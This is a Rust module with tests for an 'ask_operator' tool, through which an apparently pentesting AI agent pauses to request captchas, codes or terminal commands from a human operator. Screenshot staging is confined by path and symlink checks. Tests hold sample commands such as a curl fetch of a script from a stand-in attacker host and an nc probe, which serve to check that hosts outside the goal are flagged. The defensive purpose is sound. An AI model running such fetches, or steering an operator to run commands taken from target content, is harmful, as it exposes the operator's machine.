//! `ask_operator`: a worker formally asks the human operator for input (captcha,
//! OTP, 2FA, a decision). Ported from `server/ask_operator.go`.
//!
//! This module holds everything the tool does that does not need the agent
//! runtime: the tool definition, the transcript turn, the target-derived-host
//! tag (audit F12) and the screenshot staging, whose path and symlink checks are
//! kept exactly as strict as the Go code. Registering the tool with the worker
//! runtime, pausing the intent and emitting the activity belong to the engine.

use std::io::{self, Read};
use std::os::unix::fs::MetadataExt;
use std::path::{Component, Path, PathBuf};
use std::sync::OnceLock;

use apex_intercept::{TARGET_DOMAIN, Target, extract_targets};
use rand::RngCore;
use regex::bytes::Regex;
use serde_json::{Value, json};

use crate::chatupload::{ChatAttachment, human_bytes, user_activity_with_attachments};
use crate::rootfs::{Root, RootStat};

pub const ASK_OPERATOR_TOOL_NAME: &str = "ask_operator";
pub const ASK_OPERATOR_DESCRIPTION: &str = "Ask the human operator for input you cannot obtain yourself (a captcha solution, an email/SMS OTP code, a 2FA answer, a decision, or an action only they can perform). The question appears in this intent's chat for the operator, optionally with a screenshot, and this intent then pauses; the operator's reply resumes this run with the answer as your next input. Ask precisely, and only when you are genuinely blocked. When the block is environmental (a sandboxed or filtered network path, a missing binary or key, a proxy or TLS failure this runtime cannot fix), do not retry or work around it: include in the question the exact single command the operator should run in their own terminal, as one copy-pastable line, plus what to paste back, then wait.";

/// Text the tool returns once the question is delivered and the pause started.
pub const ASK_OPERATOR_DELIVERED: &str = "Question delivered to the operator. This intent is pausing now: finish your current step, record everything you already know as facts, and stop. The operator's reply will resume this run and arrive as your next input.";

pub const ASK_OPERATOR_MAX_IMAGE: i64 = 10 << 20;

const IMAGE_EXTS: [&str; 5] = [".png", ".jpg", ".jpeg", ".webp", ".gif"];

/// Bounds the names tried for one staged copy.
pub const ASK_OPERATOR_STAGE_TRIES: u32 = 5;

/// JSON schema of the tool's input.
pub fn ask_operator_input_schema() -> Value {
    json!({
        "type": "object",
        "properties": {
            "question": {
                "type": "string",
                "description": "What you need from the operator, precisely (e.g. 'enter the 6-digit code sent to x@y', 'solve the captcha in the attached screenshot'). For environmental blocks: the exact single command they should run in their own terminal (one line, copy-pastable) and what to paste back."
            },
            "image_path": {
                "type": "string",
                "description": "Optional path to a screenshot (png/jpg/jpeg/webp/gif, max 10MB) in your run directory, e.g. the browser_take_screenshot output. A relative path resolves from the run directory; an absolute path must be inside it. It is copied into the task uploads and shown to the operator."
            }
        },
        "required": ["question"]
    })
}

/// The transcript text of a request for `question`.
pub fn ask_operator_text(question: &str) -> String {
    format!(
        "OPERATOR INPUT REQUESTED: {question} (this intent is pausing; reply here to resume it with your answer)"
    )
}

/// Reads the network targets of a free text with the gate's command-string rules
/// (`extract_targets` on a Bash command): URLs with a scheme, IP literals,
/// IP:port, host:port and CIDR. A bare host name is not read.
pub fn command_targets(s: &str) -> Vec<Target> {
    let input = json!({ "command": s }).to_string();
    extract_targets("Bash", input.as_bytes())
}

fn goal_domain_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        // The goal gate's goalDomainRE (server/goal_gate.go), ASCII word boundaries.
        Regex::new(r"(?-u)(?i)\b[a-z0-9][a-z0-9-]{1,61}\.[a-z]{2,}(:[0-9]+)?(/\S*)?\b")
            .expect("goal domain regex")
    })
}

/// The goal targets a question is compared against: the [`command_targets`] of
/// the goal plus the bare host names the goal gate accepts, which
/// `command_targets` does not read. A match covers two labels only
/// (`app.example.com` matches as `app.example`), so each match is widened to its
/// whole dotted name; port and path are left out and the name is lowercased.
pub fn goal_targets(goal: &str) -> Vec<Target> {
    let mut out = command_targets(goal);
    let b = goal.as_bytes();
    let mut end = 0usize;
    for m in goal_domain_re().find_iter(b) {
        if m.start() < end {
            continue; // inside a name already taken
        }
        let mut start = m.start();
        while start > 0 && is_host_byte(b[start - 1]) {
            start -= 1;
        }
        end = m.start();
        while end < b.len() && is_host_byte(b[end]) {
            end += 1;
        }
        let h = goal[start..end]
            .trim_matches(|c| c == '.' || c == '-')
            .to_ascii_lowercase();
        if !h.is_empty() {
            out.push(Target {
                kind: TARGET_DOMAIN.to_string(),
                host: h,
                port: 0,
            });
        }
    }
    out
}

fn is_host_byte(c: u8) -> bool {
    c == b'.' || c == b'-' || c.is_ascii_alphanumeric()
}

/// The hosts a question names that are not among the goal targets, without
/// duplicates, in order of appearance (audit F12). Such a host came from
/// somewhere other than the operator's goal, most likely from target content the
/// worker read. Hosts are compared without the port. An empty goal list makes
/// every named host count.
pub fn target_derived_hosts(question: &str, goal: &[Target]) -> Vec<String> {
    let in_goal: std::collections::HashSet<&str> = goal.iter().map(|g| g.host.as_str()).collect();
    let mut seen = std::collections::HashSet::new();
    let mut out = Vec::new();
    for t in command_targets(question) {
        if !in_goal.contains(t.host.as_str()) && seen.insert(t.host.clone()) {
            out.push(t.host);
        }
    }
    out
}

/// Builds the transcript turn of a request. `derived` lists the hosts of
/// [`target_derived_hosts`]: when there are any, they are stored as a field of
/// the detail payload for the operator UI, which tags the request with them. The
/// text is unchanged, and the request is delivered and paused the same way.
pub fn ask_operator_activity(
    text: &str,
    att: &[ChatAttachment],
    derived: &[String],
) -> apex_db::exploration::Activity {
    let mut a = user_activity_with_attachments("worker", text, att);
    if !derived.is_empty() {
        // The UI reads the JSON form only with an attachments array.
        a.detail = json!({
            "text": text,
            "attachments": att,
            "target_derived_hosts": derived,
        })
        .to_string();
    }
    a
}

const INSIDE_ERR: &str = "image_path must stay inside the run directory";
const NOT_READABLE: &str = "image not readable";

/// Go's `filepath.Ext`.
fn go_ext(p: &str) -> &str {
    for (i, c) in p.char_indices().rev() {
        if c == '/' {
            break;
        }
        if c == '.' {
            return &p[i..];
        }
    }
    ""
}

fn go_base(p: &str) -> &str {
    let t = p.trim_end_matches('/');
    if t.is_empty() {
        return if p.is_empty() { "." } else { "/" };
    }
    t.rsplit('/').next().unwrap_or(t)
}

/// Lexical clean of a path (Go's `filepath.Clean`).
fn clean(p: &Path) -> PathBuf {
    let mut out = PathBuf::new();
    let mut rooted = false;
    for c in p.components() {
        match c {
            Component::RootDir => {
                rooted = true;
                out.push("/");
            }
            Component::CurDir | Component::Prefix(_) => {}
            Component::ParentDir => {
                let can_pop = out
                    .components()
                    .next_back()
                    .is_some_and(|l| matches!(l, Component::Normal(_)));
                if can_pop {
                    out.pop();
                } else if !rooted {
                    out.push("..");
                }
            }
            Component::Normal(s) => out.push(s),
        }
    }
    if out.as_os_str().is_empty() {
        PathBuf::from(".")
    } else {
        out
    }
}

/// Go's `filepath.IsLocal` for an already cleaned path.
fn is_local(p: &Path) -> bool {
    if p.is_absolute() || p.as_os_str().is_empty() {
        return false;
    }
    let mut comps = p.components().peekable();
    if comps.peek().is_none() {
        return false;
    }
    comps.all(|c| matches!(c, Component::Normal(_) | Component::CurDir))
}

/// Maps `src` onto a path relative to the task root. Relative paths resolve from
/// `run_name`, the run directory of the agent that asks (`i<intentID>`, or
/// `main`). An absolute path must be inside that run directory. `..` segments,
/// paths outside the run directory and non-images are refused.
pub fn ask_operator_image_rel(
    task_dir: &Path,
    run_name: &str,
    src: &str,
) -> Result<PathBuf, String> {
    let src = src.trim();
    let ext = go_ext(src).to_lowercase();
    if !IMAGE_EXTS.contains(&ext.as_str()) {
        return Err(format!(
            "image_path must be a png/jpg/jpeg/webp/gif file, got {:?}",
            go_base(src)
        ));
    }
    if src.split('/').any(|s| s == "..") {
        return Err(INSIDE_ERR.to_string());
    }
    let rel = if Path::new(src).is_absolute() {
        match clean(Path::new(src)).strip_prefix(clean(task_dir)) {
            Ok(r) => clean(r),
            Err(_) => return Err(INSIDE_ERR.to_string()),
        }
    } else {
        clean(&Path::new(run_name).join(src))
    };
    let in_run = rel == Path::new(run_name) || rel.starts_with(run_name);
    if !is_local(&rel) || !in_run {
        return Err(INSIDE_ERR.to_string());
    }
    Ok(rel)
}

/// Refuses a symlink in any component of `rel` below the task root. A root that
/// follows links inside itself would otherwise read a link from the run
/// directory to a sibling.
pub fn ask_operator_reject_symlinks(root: &Root, rel: &Path) -> Result<(), String> {
    let parts: Vec<_> = rel.components().collect();
    let mut prefix = PathBuf::new();
    for (i, part) in parts.iter().enumerate() {
        prefix.push(part.as_os_str());
        let info = root.lstat(&prefix).map_err(|_| NOT_READABLE.to_string())?;
        if info.is_symlink() {
            return Err(INSIDE_ERR.to_string());
        }
        if i < parts.len() - 1 && !info.is_dir() {
            return Err(NOT_READABLE.to_string());
        }
    }
    Ok(())
}

/// Opens `rel` under the task root and requires the opened file to be the
/// regular file `lst` describes. The root refuses a path outside the task, and
/// the open does not follow the last component.
pub fn open_ask_operator_image(
    root: &Root,
    rel: &Path,
    lst: &RootStat,
) -> Result<std::fs::File, String> {
    if !lst.is_regular() {
        return Err("image_path must be a regular file".to_string());
    }
    let f = root.open_read(rel).map_err(|_| NOT_READABLE.to_string())?;
    match f.metadata() {
        Ok(m) if m.dev() == lst.dev && m.ino() == lst.ino => Ok(f),
        _ => Err("image changed while it was read".to_string()),
    }
}

/// Returns `tasks/<id>/uploads` as a root anchored at the task directory. A
/// symlink or anything else that is not a directory is refused: the copy would
/// be written through it.
pub fn ask_operator_uploads_root(task_root: &Root) -> Result<Root, String> {
    let not_dir = || "the task uploads directory is not a directory".to_string();
    match task_root.mkdir(Path::new("uploads"), 0o755) {
        Ok(()) => {}
        Err(e) if e.kind() == io::ErrorKind::AlreadyExists => {}
        Err(e) => return Err(e.to_string()),
    }
    let fi = task_root
        .lstat(Path::new("uploads"))
        .map_err(|_| not_dir())?;
    if fi.is_symlink() || !fi.is_dir() {
        return Err(not_dir());
    }
    task_root
        .open_root(Path::new("uploads"))
        .map_err(|_| not_dir())
}

/// The file name of a staged copy. It cannot be predicted, so it cannot be
/// prepared in `uploads/` ahead of the copy.
pub fn ask_operator_stage_name(ext: &str) -> String {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let mut b = [0u8; 4];
    rand::thread_rng().fill_bytes(&mut b);
    format!("ask-operator-{nanos}-{}{ext}", hex::encode(b))
}

/// Copies the referenced image into the task's uploads dir (`tasks/<id>/uploads`,
/// where the transcript attachment card resolves) and returns the attachment
/// descriptor. The image is read from the run directory of the agent that asks:
/// `tasks/<id>/i<intentID>` for a worker, `tasks/<id>/main` without an intent.
/// The copy is a new file, mode 0640: an existing name is never opened or
/// replaced. An empty `src` returns no attachment.
pub fn stage_ask_operator_image(
    data_dir: &Path,
    task_id: i64,
    intent_id: i64,
    src: &str,
) -> Result<Vec<ChatAttachment>, String> {
    stage_ask_operator_image_with(data_dir, task_id, intent_id, src, &ask_operator_stage_name)
}

/// [`stage_ask_operator_image`] with the name generator injected (for tests).
pub fn stage_ask_operator_image_with(
    data_dir: &Path,
    task_id: i64,
    intent_id: i64,
    src: &str,
    stage_name: &dyn Fn(&str) -> String,
) -> Result<Vec<ChatAttachment>, String> {
    let src = src.trim();
    if src.is_empty() {
        return Ok(Vec::new());
    }
    let task_rel = PathBuf::from("tasks").join(task_id.to_string());
    let run_name = if intent_id > 0 {
        format!("i{intent_id}")
    } else {
        "main".to_string()
    };
    // Every lookup is anchored at the task directory: a run directory or an
    // intermediate directory swapped for a symlink cannot leave the task.
    let data_root = Root::open(data_dir).map_err(|_| NOT_READABLE.to_string())?;
    let task_root = data_root
        .open_root(&task_rel)
        .map_err(|_| NOT_READABLE.to_string())?;
    match task_root.lstat(Path::new(&run_name)) {
        Ok(ri) if !ri.is_symlink() && ri.is_dir() => {}
        _ => return Err(INSIDE_ERR.to_string()),
    }
    let rel = ask_operator_image_rel(&data_dir.join(&task_rel), &run_name, src)?;
    ask_operator_reject_symlinks(&task_root, &rel)?;
    let st = match task_root.lstat(&rel) {
        Ok(st) if st.is_regular() => st,
        _ => return Err(NOT_READABLE.to_string()),
    };
    if st.size > ASK_OPERATOR_MAX_IMAGE {
        return Err(format!(
            "image too large ({}, max 10MB)",
            human_bytes(st.size)
        ));
    }
    let input = open_ask_operator_image(&task_root, &rel, &st)?;
    let uploads = ask_operator_uploads_root(&task_root)?;
    let ext = rel
        .to_str()
        .map(|s| go_ext(s).to_lowercase())
        .unwrap_or_default();
    let mut try_no = 1;
    let (name, mut out) = loop {
        let name = stage_name(&ext);
        match uploads.create_new(Path::new(&name), 0o640) {
            Ok(f) => break (name, f),
            Err(e)
                if e.kind() == io::ErrorKind::AlreadyExists
                    && try_no < ASK_OPERATOR_STAGE_TRIES =>
            {
                try_no += 1;
            }
            Err(e) => return Err(e.to_string()),
        }
    };
    let discard = |out: std::fs::File, name: &str| {
        drop(out);
        let _ = uploads.remove(Path::new(name));
    };
    let n = match io::copy(&mut input.take(ASK_OPERATOR_MAX_IMAGE as u64 + 1), &mut out) {
        Ok(n) => n as i64,
        Err(e) => {
            discard(out, &name);
            return Err(e.to_string());
        }
    };
    if n > ASK_OPERATOR_MAX_IMAGE {
        discard(out, &name);
        return Err(format!("image too large ({}, max 10MB)", human_bytes(n)));
    }
    if let Err(e) = out.sync_all() {
        discard(out, &name);
        return Err(e.to_string());
    }
    drop(out);
    Ok(vec![ChatAttachment {
        path: format!("uploads/{name}"),
        name,
        size: n,
        abs: String::new(),
    }])
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::cell::Cell;
    use std::os::unix::fs::{PermissionsExt, symlink};

    fn write(p: &Path, s: &str) {
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, s).unwrap();
    }

    /// Creates tasks/7/i3 and tasks/7/main under a new data directory, each with
    /// a shot.png, and returns the data directory and the task directory.
    fn run_dirs() -> (tempfile::TempDir, PathBuf) {
        let dir = tempfile::tempdir().unwrap();
        let task_dir = dir.path().join("tasks/7");
        for leaf in ["i3", "main"] {
            write(
                &task_dir.join(leaf).join("shot.png"),
                &format!("png of {leaf}"),
            );
        }
        (dir, task_dir)
    }

    fn stage(dir: &Path, intent: i64, src: &str) -> Result<Vec<ChatAttachment>, String> {
        stage_ask_operator_image(dir, 7, intent, src)
    }

    #[test]
    fn stage_image_confinement() {
        let dir = tempfile::tempdir().unwrap();
        let d = dir.path();
        let task_dir = d.join("tasks/7");
        let run_dir = task_dir.join("i3");
        let src = run_dir.join("shot.png");
        write(&src, "fakepng");

        // no image -> no attachment
        assert_eq!(stage(d, 3, "").unwrap(), vec![]);

        // relative path from the run directory (worker CWD)
        let att = stage(d, 3, "shot.png").unwrap();
        assert_eq!(att.len(), 1);
        assert!(att[0].path.starts_with("uploads/ask-operator-") && att[0].path.ends_with(".png"));
        assert_eq!(
            std::fs::read_to_string(task_dir.join("uploads").join(&att[0].name)).unwrap(),
            "fakepng"
        );
        assert!(
            !run_dir.join("uploads").exists(),
            "the copy must not be staged in the run directory"
        );

        // absolute path still accepted when it stays inside the run dir
        assert_eq!(stage(d, 3, src.to_str().unwrap()).unwrap().len(), 1);

        // wrong extension rejected
        write(&run_dir.join("payload.exe"), "x");
        assert!(stage(d, 3, "payload.exe").unwrap_err().contains("png/jpg"));

        // missing file rejected
        assert!(stage(d, 3, "nope.png").is_err());

        // The task directory, the main agent's run directory, another task and the
        // data directory are outside the worker's run directory, by absolute path.
        let outside = d.join("outside.png");
        let in_task = task_dir.join("shot.png");
        let in_main = task_dir.join("main/shot.png");
        let other = d.join("tasks/8/i3/shot.png");
        for file in [&outside, &in_task, &in_main, &other] {
            write(file, "x");
            assert!(
                stage(d, 3, file.to_str().unwrap()).is_err(),
                "outside-path {}",
                file.display()
            );
        }
        for rel in ["../shot.png", "../main/shot.png", "../../../outside.png"] {
            assert!(stage(d, 3, rel).is_err(), "{rel}");
        }

        // A symlink leading out of the run directory is refused, as the last
        // component and as a directory on the way.
        symlink(&outside, run_dir.join("link.png")).unwrap();
        symlink(&task_dir, run_dir.join("up")).unwrap();
        for p in [
            "link.png",
            run_dir.join("link.png").to_str().unwrap(),
            "up/shot.png",
        ] {
            assert!(stage(d, 3, p).is_err(), "symlink-out {p}");
        }

        // Without an intent the image is read from the main agent's run directory.
        write(&task_dir.join("main/shot.png"), "main");
        stage(d, 0, "shot.png").unwrap();
        assert!(stage(d, 0, src.to_str().unwrap()).is_err());
    }

    #[test]
    fn stage_image_name_and_mode() {
        let (dir, task_dir) = run_dirs();
        let re = regex::Regex::new(r"^ask-operator-\d+-[0-9a-f]{8}\.png$").unwrap();
        let mut seen = std::collections::HashSet::new();
        for (intent, leaf) in [(3, "i3"), (0, "main"), (3, "i3")] {
            let att = stage(dir.path(), intent, "shot.png").unwrap();
            assert_eq!(att.len(), 1);
            let a = &att[0];
            assert!(re.is_match(&a.name), "{}", a.name);
            assert_eq!(a.path, format!("uploads/{}", a.name));
            assert!(seen.insert(a.name.clone()), "name reused");
            let staged = task_dir.join("uploads").join(&a.name);
            assert_eq!(
                std::fs::read_to_string(&staged).unwrap(),
                format!("png of {leaf}")
            );
            let md = std::fs::symlink_metadata(&staged).unwrap();
            assert!(md.is_file());
            assert_eq!(md.permissions().mode() & 0o777, 0o640);
        }
        assert!(task_dir.join("uploads").is_dir());

        // A directory with an image name is not staged.
        std::fs::create_dir(task_dir.join("i3/dir.png")).unwrap();
        assert!(stage(dir.path(), 3, "dir.png").is_err());
        assert_eq!(
            std::fs::read_dir(task_dir.join("uploads")).unwrap().count(),
            seen.len()
        );
    }

    #[test]
    fn stage_image_refuses_symlinked_uploads() {
        let (dir, task_dir) = run_dirs();
        let outside = tempfile::tempdir().unwrap();
        let uploads = task_dir.join("uploads");
        symlink(outside.path(), &uploads).unwrap();
        for intent in [3, 0] {
            assert!(
                stage(dir.path(), intent, "shot.png").is_err(),
                "intent {intent}"
            );
        }
        assert_eq!(std::fs::read_dir(outside.path()).unwrap().count(), 0);
        assert!(
            std::fs::symlink_metadata(&uploads)
                .unwrap()
                .file_type()
                .is_symlink()
        );

        std::fs::remove_file(&uploads).unwrap();
        std::fs::write(&uploads, "a file").unwrap();
        assert!(stage(dir.path(), 3, "shot.png").is_err());
        assert_eq!(std::fs::read_to_string(&uploads).unwrap(), "a file");
    }

    #[test]
    fn stage_image_never_overwrites() {
        let (dir, task_dir) = run_dirs();
        let uploads = task_dir.join("uploads");
        std::fs::create_dir(&uploads).unwrap();
        let (taken, linked) = ("ask-operator-taken.png", "ask-operator-linked.png");
        std::fs::write(uploads.join(taken), "kept").unwrap();
        let target_dir = tempfile::tempdir().unwrap();
        let target = target_dir.path().join("target.png");
        symlink(&target, uploads.join(linked)).unwrap();
        let names = [taken, linked];
        let unchanged = || {
            assert_eq!(
                std::fs::read_to_string(uploads.join(taken)).unwrap(),
                "kept"
            );
            assert!(!target.exists(), "the copy went through the symlink");
        };

        let calls = Cell::new(0usize);
        let namer = |ext: &str| {
            calls.set(calls.get() + 1);
            if calls.get() <= names.len() {
                names[calls.get() - 1].to_string()
            } else {
                ask_operator_stage_name(ext)
            }
        };
        let att = stage_ask_operator_image_with(dir.path(), 7, 3, "shot.png", &namer).unwrap();
        assert_eq!(att.len(), 1);
        assert!(att[0].name != taken && att[0].name != linked);
        assert_eq!(calls.get(), names.len() + 1);
        unchanged();

        calls.set(0);
        let always_taken = |_: &str| {
            calls.set(calls.get() + 1);
            names[calls.get() % names.len()].to_string()
        };
        assert!(
            stage_ask_operator_image_with(dir.path(), 7, 3, "shot.png", &always_taken).is_err()
        );
        assert_eq!(calls.get(), ASK_OPERATOR_STAGE_TRIES as usize);
        unchanged();
    }

    /// The image is opened only when it is still the file the lstat saw.
    #[test]
    fn open_image_refuses_swap() {
        let (dir, task_dir) = run_dirs();
        let root = Root::open(&task_dir).unwrap();
        let src = task_dir.join("i3/shot.png");
        let rel = Path::new("i3/shot.png");
        let outside = dir.path().join("outside.png");
        std::fs::write(&outside, "outside").unwrap();
        let lst = root.lstat(rel).unwrap();
        open_ask_operator_image(&root, rel, &lst).expect("unchanged file");

        // Another file takes the path: both exist at once, so the inode differs.
        let other = task_dir.join("i3/other.png");
        std::fs::write(&other, "other").unwrap();
        std::fs::rename(&other, &src).unwrap();
        assert!(
            open_ask_operator_image(&root, rel, &lst).is_err(),
            "opened a replaced file"
        );

        // A symlink to a file outside the run directory takes the path.
        std::fs::remove_file(&src).unwrap();
        symlink(&outside, &src).unwrap();
        assert!(
            open_ask_operator_image(&root, rel, &lst).is_err(),
            "opened a symlink target"
        );
        // The swap came before the lstat: the last component is a symlink.
        let lst = root.lstat(rel).unwrap();
        assert!(open_ask_operator_image(&root, rel, &lst).is_err());
    }

    #[test]
    fn stage_image_rejects_run_dir_symlink() {
        let (dir, task_dir) = run_dirs();
        let run_dir = task_dir.join("i3");
        std::fs::rename(&run_dir, task_dir.join("i3.real")).unwrap();
        symlink("/", &run_dir).unwrap();
        let outside_run = task_dir.join("shot.png");
        std::fs::write(&outside_run, "outside the run dir").unwrap();
        assert!(stage(dir.path(), 3, outside_run.to_str().unwrap()).is_err());
        assert!(stage(dir.path(), 3, "shot.png").is_err());
    }

    #[test]
    fn stage_image_rejects_sibling_symlink() {
        let (dir, task_dir) = run_dirs();
        symlink("../main", task_dir.join("i3/sibling")).unwrap();
        assert!(stage(dir.path(), 3, "sibling/shot.png").is_err());
    }

    #[test]
    fn stage_image_rejects_uploads_symlink() {
        let (dir, task_dir) = run_dirs();
        let outside = tempfile::tempdir().unwrap();
        symlink(outside.path(), task_dir.join("uploads")).unwrap();
        assert!(stage(dir.path(), 3, "shot.png").is_err());
        assert_eq!(
            std::fs::read_dir(outside.path()).unwrap().count(),
            0,
            "wrote outside the task"
        );
    }

    #[test]
    fn stage_image_size_limit() {
        let (dir, task_dir) = run_dirs();
        let big = task_dir.join("i3/big.png");
        let f = std::fs::File::create(&big).unwrap();
        f.set_len(ASK_OPERATOR_MAX_IMAGE as u64 + 1).unwrap();
        let err = stage(dir.path(), 3, "big.png").unwrap_err();
        assert!(err.starts_with("image too large"), "{err}");
        assert!(
            !task_dir.join("uploads").exists()
                || std::fs::read_dir(task_dir.join("uploads")).unwrap().count() == 0
        );
    }

    #[test]
    fn activity_shape() {
        let att = vec![ChatAttachment {
            name: "ask-operator-1.png".into(),
            path: "uploads/ask-operator-1.png".into(),
            size: 7,
            abs: String::new(),
        }];
        let a = user_activity_with_attachments(
            "worker",
            "OPERATOR INPUT REQUESTED: solve the captcha",
            &att,
        );
        assert_eq!((a.kind.as_str(), a.worker.as_str()), ("user", "worker"));
        let v: Value = serde_json::from_str(&a.detail).unwrap();
        assert!(
            v["text"]
                .as_str()
                .unwrap()
                .starts_with("OPERATOR INPUT REQUESTED")
        );
        assert_eq!(v["attachments"].as_array().unwrap().len(), 1);
        assert_eq!(v["attachments"][0]["path"], att[0].path.as_str());
    }

    /// F12: a host the question names outside the goal targets tags the request;
    /// a host of the goal, written alone or inside a URL, does not.
    #[test]
    fn target_derived_hosts_cases() {
        let goal =
            command_targets("Test https://app.example.com/login and 10.0.0.5:8080 for auth bypass");
        let bare = goal_targets(
            "Find auth bypass on app.example.com; success = a request that reads another user's profile",
        );
        let cases: Vec<(&str, &str, &[Target], Vec<&str>)> = vec![
            (
                "in-goal host",
                "Please run: nc -v 10.0.0.5:8443 and paste the banner",
                &goal,
                vec![],
            ),
            (
                "out-of-goal host",
                "Please run: curl -s http://evil.example.net/x.sh and paste the output",
                &goal,
                vec!["evil.example.net"],
            ),
            (
                "URL with an in-goal host",
                "Run curl -sk https://app.example.com/api/v2/me?id=1 in your terminal",
                &goal,
                vec![],
            ),
            (
                "empty goal list tags any host",
                "Run curl -sk https://app.example.com/api/v2/me",
                &[],
                vec!["app.example.com"],
            ),
            (
                "no host",
                "Enter the 6-digit code sent to the test account",
                &goal,
                vec![],
            ),
            (
                "URL with a bare-domain goal host",
                "Run curl -sk https://app.example.com:8443/api/v2/me in your terminal",
                &bare,
                vec![],
            ),
            (
                "out-of-goal host with a bare-domain goal",
                "Please run: curl -s http://evil.example.net/x.sh and paste the output",
                &bare,
                vec!["evil.example.net"],
            ),
        ];
        for (name, question, goal, want) in cases {
            assert_eq!(target_derived_hosts(question, goal), want, "{name}");
        }
    }

    #[test]
    fn goal_targets_widens_bare_names() {
        let hosts: Vec<_> = goal_targets("Find bugs on App.Example.com:8443/x and api.test.io.")
            .into_iter()
            .map(|t| t.host)
            .collect();
        assert!(hosts.contains(&"app.example.com".to_string()), "{hosts:?}");
        assert!(hosts.contains(&"api.test.io".to_string()), "{hosts:?}");
    }

    /// The tag is a field of the detail payload: the text stays the question, and
    /// an untagged request without a screenshot keeps its plain-text form.
    #[test]
    fn activity_tag() {
        let text = "OPERATOR INPUT REQUESTED: run curl http://evil.example.net/";
        let a = ask_operator_activity(text, &[], &[]);
        assert_eq!((a.detail.as_str(), a.summary.as_str()), ("", text));
        let a = ask_operator_activity(text, &[], &["evil.example.net".to_string()]);
        let v: Value = serde_json::from_str(&a.detail).unwrap();
        assert_eq!(v["text"], text);
        assert_eq!(a.summary, text);
        assert_eq!(v["attachments"], json!([]), "attachments must be an array");
        assert_eq!(v["target_derived_hosts"].as_array().unwrap().len(), 1);
    }

    /// The tool description must tell agents what to do on environmental blocks:
    /// hand the operator one copy-pastable command instead of retrying.
    #[test]
    fn env_handoff_guidance() {
        for marker in ["copy-pastable", "do not retry or work around"] {
            assert!(
                ASK_OPERATOR_DESCRIPTION.contains(marker),
                "ask_operator description missing env-handoff marker {marker:?}"
            );
        }
        assert_eq!(ask_operator_input_schema()["required"], json!(["question"]));
    }

    #[test]
    fn image_rel_rules() {
        let task = Path::new("/d/tasks/7");
        assert_eq!(
            ask_operator_image_rel(task, "i3", "a/b.PNG").unwrap(),
            Path::new("i3/a/b.PNG")
        );
        assert_eq!(
            ask_operator_image_rel(task, "i3", "/d/tasks/7/i3/s.jpg").unwrap(),
            Path::new("i3/s.jpg")
        );
        for bad in [
            "/d/tasks/7/main/s.png",
            "/d/tasks/7/s.png",
            "/d/tasks/7/i33/s.png",
            "../s.png",
            "/etc/x.png",
            "a/../b.png",
        ] {
            assert!(ask_operator_image_rel(task, "i3", bad).is_err(), "{bad}");
        }
        assert!(
            ask_operator_image_rel(task, "i3", "x.svg")
                .unwrap_err()
                .contains("png/jpg")
        );
    }
}
